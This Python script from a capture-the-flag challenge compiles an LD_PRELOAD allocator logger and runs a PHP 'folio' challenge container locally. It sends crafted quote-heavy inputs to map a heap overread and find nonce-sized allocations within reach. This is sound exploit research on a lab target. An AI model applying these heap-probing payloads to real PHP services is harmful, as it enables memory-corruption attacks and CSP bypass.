#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import os
import re
import subprocess
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
WORK = ROOT / "work"
JSON_OUT = ROOT / "75_preload_liveness_probe.json"
TEXT_OUT = ROOT / "75_preload_liveness_probe.out"
PRELOAD_C = WORK / "75_preload_liveness.c"
PRELOAD_SO = WORK / "75_preload_liveness.so"
CONTAINER = "xdd-codex08-liveness"
REMOTE_LOG = "/tmp/codex75_liveness.log"
BASE = "http://127.0.0.1:28080"


def load_probe72():
    spec = importlib.util.spec_from_file_location("probe72", ROOT / "72_ldpreload_folio_alloc_logger.py")
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load probe72")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe72 = load_probe72()


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

static __thread int guard;
static int log_fd = -2;
static unsigned long seq_no;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX75_LOG");
    if (!path || !*path) path = "/tmp/codex75_liveness.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static void caller_info(void *caller, const char **file_out, const char **sym_out) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    *file_out = base_name(info.dli_fname);
    *sym_out = info.dli_sname ? info.dli_sname : "?";
}

static void log_event(const char *func, size_t a, void *ret, void *p1, void *caller) {
    if (guard) return;
    guard = 1;
    const char *file = "?";
    const char *sym = "?";
    caller_info(caller, &file, &sym);
    int interesting = 0;
    if (!strcmp(func, "_efree")) interesting = 1;
    if (strstr(file, "folio.so")) interesting = 1;
    if ((!strcmp(func, "_emalloc") || !strcmp(func, "_erealloc")) && a <= 10000) interesting = 1;
    if (!interesting) {
        guard = 0;
        return;
    }
    char buf[512];
    unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
    int n = snprintf(
        buf,
        sizeof(buf),
        "seq=%lu pid=%ld func=%s a=%zu ret=%p p1=%p caller=%p file=%s sym=%s\n",
        seq,
        (long)getpid(),
        func,
        a,
        ret,
        p1,
        caller,
        file,
        sym
    );
    int fd = get_log_fd();
    if (fd >= 0 && n > 0) syscall(SYS_write, fd, buf, (size_t)n);
    guard = 0;
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    log_event("_emalloc", size, ret, NULL, __builtin_return_address(0));
    return ret;
}

void *_erealloc(void *ptr, size_t size) {
    static void *(*real_fn)(void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_erealloc");
    void *ret = real_fn ? real_fn(ptr, size) : NULL;
    log_event("_erealloc", size, ret, ptr, __builtin_return_address(0));
    return ret;
}

void _efree(void *ptr) {
    static void (*real_fn)(void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_efree");
    log_event("_efree", 0, ptr, ptr, __builtin_return_address(0));
    if (real_fn) real_fn(ptr);
}
'''


LINE_RE = re.compile(
    r"seq=(?P<seq>\d+) pid=(?P<pid>\d+) func=(?P<func>\S+) a=(?P<a>\d+) ret=(?P<ret>\S+) "
    r"p1=(?P<p1>\S+) caller=(?P<caller>\S+) file=(?P<file>\S+) sym=(?P<sym>\S+)"
)


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(ROOT.parents[2]), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def compile_liveness() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/75_preload_liveness.so work/75_preload_liveness.c -ldl",
        ],
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def start_stack() -> dict:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run(["docker", "rm", "-f", "xdd-codex08-preload"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run(["docker", "rm", "-f", "xdd-codex08-local"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker", "run", "-d",
            "--name", CONTAINER,
            "--platform", "linux/amd64",
            "-v", f"{PRELOAD_SO}:/tmp/codex75_preload.so:ro",
            "-e", "LD_PRELOAD=/tmp/codex75_preload.so",
            "-e", f"CODEX75_LOG={REMOTE_LOG}",
            "-e", "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_dom_clobber}",
            "-e", "STAMP_DIFFICULTY=1",
            "-p", "28080:8080",
            "-p", "28081:8081",
            probe72.IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = probe72.req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.25)
    raise RuntimeError("liveness stack not ready")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def clear_log() -> None:
    docker_exec(": > " + REMOTE_LOG + "; chmod 666 " + REMOTE_LOG, timeout=10)


def read_log() -> str:
    return docker_exec("cat " + REMOTE_LOG + " 2>/dev/null || true", timeout=20).stdout


def ptr_int(s: str) -> int | None:
    if not s or s == "(nil)" or not s.startswith("0x"):
        return None
    return int(s, 16)


def parse(raw: str) -> list[dict]:
    events = []
    for line in raw.splitlines():
        m = LINE_RE.search(line)
        if not m:
            continue
        d = m.groupdict()
        d["seq"] = int(d["seq"])
        d["a"] = int(d["a"])
        d["ret_int"] = ptr_int(d["ret"])
        d["p1_int"] = ptr_int(d["p1"])
        events.append(d)
    return events


def escaped_len(data: bytes) -> int:
    return sum(6 if b == ord("'") or b == ord('"') else 5 if b == ord("&") else 4 if b in (ord("<"), ord(">")) else 1 for b in data)


def cases() -> list[tuple[str, bytes]]:
    return [
        ("known_raw_overread", b"''''" + (0x1800).to_bytes(2, "little")),
        ("quotes_only_q512", b"'" * 512),
        ("quotes_len1800_q512", b"'" * 512 + (0x1800).to_bytes(2, "little")),
        ("quotes_only_q518", b"'" * 518),
        ("quotes_len1800_q518", b"'" * 518 + (0x1800).to_bytes(2, "little")),
    ]


def analyze(label: str, name: bytes, status: int, headers: dict, raw_log: str) -> dict:
    events = parse(raw_log)
    folio = [e for e in events if e["file"] == "folio.so" and e["func"] == "_emalloc"]
    if len(folio) < 3 or folio[0]["ret_int"] is None:
        return {"label": label, "status": status, "event_count": len(events), "error": "missing folio trio"}
    first_folio_seq = folio[0]["seq"]
    name_ptr = folio[0]["ret_int"]
    write_end = 0x18 + escaped_len(name) + 1
    active: dict[int, dict] = {}
    for e in events:
        if e["seq"] >= first_folio_seq:
            break
        if e["func"] == "_emalloc" and e["ret_int"] is not None:
            active[e["ret_int"]] = {"seq": e["seq"], "size": e["a"], "file": e["file"], "sym": e["sym"], "ret": e["ret"]}
        elif e["func"] == "_erealloc":
            if e["p1_int"] is not None:
                active.pop(e["p1_int"], None)
            if e["ret_int"] is not None:
                active[e["ret_int"]] = {"seq": e["seq"], "size": e["a"], "file": e["file"], "sym": e["sym"], "ret": e["ret"]}
        elif e["func"] == "_efree" and e["p1_int"] is not None:
            active.pop(e["p1_int"], None)
    reachable = []
    for ptr, item in active.items():
        delta = ptr - name_ptr
        if 0 < delta <= write_end:
            item = dict(item)
            item["delta"] = delta
            reachable.append(item)
    nonce_reachable = [x for x in reachable if 48 <= x["size"] <= 80]
    return {
        "label": label,
        "status": status,
        "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", headers.get("Content-Security-Policy", ""))),
        "event_count": len(events),
        "raw_len": len(name),
        "escaped_len": escaped_len(name),
        "name_alloc": {"seq": folio[0]["seq"], "size": folio[0]["a"], "ret": folio[0]["ret"]},
        "memo_delta": folio[1]["ret_int"] - name_ptr if folio[1]["ret_int"] is not None else None,
        "write_end_delta": write_end,
        "active_pre_count": len(active),
        "reachable_active_pre": sorted(reachable, key=lambda x: x["delta"])[:20],
        "reachable_active_pre_count": len(reachable),
        "reachable_nonce_sized_count": len(nonce_reachable),
        "reachable_nonce_sized": nonce_reachable,
    }


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_liveness()
    start_info = start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = probe72.create_note(name, b"", f"codex75-{idx}")
            clear_log()
            status, headers, _body = probe72.req(loc + "&" + urllib.parse.urlencode({"carry": "CARRY75"}), timeout=6)
            raw = read_log()
            (WORK / f"75_liveness_{label}.log").write_text(raw)
            results.append(analyze(label, name, status, headers, raw))
    finally:
        stop_stack()

    summary = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r.get("status")) for r in results)),
        "reachable_active_pre_cases": [r["label"] for r in results if r.get("reachable_active_pre_count")],
        "reachable_nonce_sized_cases": [r["label"] for r in results if r.get("reachable_nonce_sized_count")],
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# preload liveness probe",
        f"case_count={summary['case_count']} status_counts={summary['status_counts']} "
        f"reachable_active_pre_cases={summary['reachable_active_pre_cases']} "
        f"reachable_nonce_sized_cases={summary['reachable_nonce_sized_cases']}",
    ]
    for r in results:
        lines.append(
            f"{r['label']}: status={r.get('status')} normal_nonce={r.get('normal_nonce')} "
            f"raw={r.get('raw_len')} esc={r.get('escaped_len')} write_end={r.get('write_end_delta')} "
            f"memo_delta={r.get('memo_delta')} active_pre={r.get('active_pre_count')} "
            f"reachable={r.get('reachable_active_pre')} nonce_reach={r.get('reachable_nonce_sized')}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
